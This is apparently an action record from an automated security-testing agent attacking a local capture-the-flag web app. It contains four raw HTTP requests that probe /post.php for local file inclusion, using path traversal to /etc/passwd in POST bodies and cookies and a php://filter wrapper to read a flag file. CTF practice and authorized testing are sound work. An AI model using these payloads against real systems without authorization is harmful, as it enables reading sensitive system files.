# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"post_body_traversal","params":{"max-body-size":400,"packet":"POST /post.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 34\r\nConnection: close\r\n\r\nid=../../../../etc/passwd","timeout":15},"reason":"测试 POST 体传递 id 是否绕过 GET 过滤（$_REQUEST 差异）","tool_name":"do_http_request"},{"identifier":"post_body_phpfilter","params":{"max-body-size":400,"packet":"POST /post.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nContent-Type: application/x-www-form-urlencoded\r\nConnection: close\r\n\r\nid=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3D%2FFLAG.php","timeout":15},"reason":"POST 体传 php://filter 读取 FLAG","tool_name":"do_http_request"},{"identifier":"post_get_clean_body_payload","params":{"max-body-size":400,"packet":"POST /post.php?id=ScriptKiddie.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nContent-Type: application/x-www-form-urlencoded\r\nConnection: close\r\n\r\nid=../../../../etc/passwd","timeout":15},"reason":"GET 清白 + POST 负载，检测参数源不一致","tool_name":"do_http_request"},{"identifier":"cookie_id_payload","params":{"max-body-size":400,"packet":"GET /post.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nCookie: id=../../../../etc/passwd\r\nConnection: close\r\n\r\n","timeout":15},"reason":"检查 Cookie 是否参与 include 参数","tool_name":"do_http_request"}],"identifier":"post_body_param_source_probe"}
```

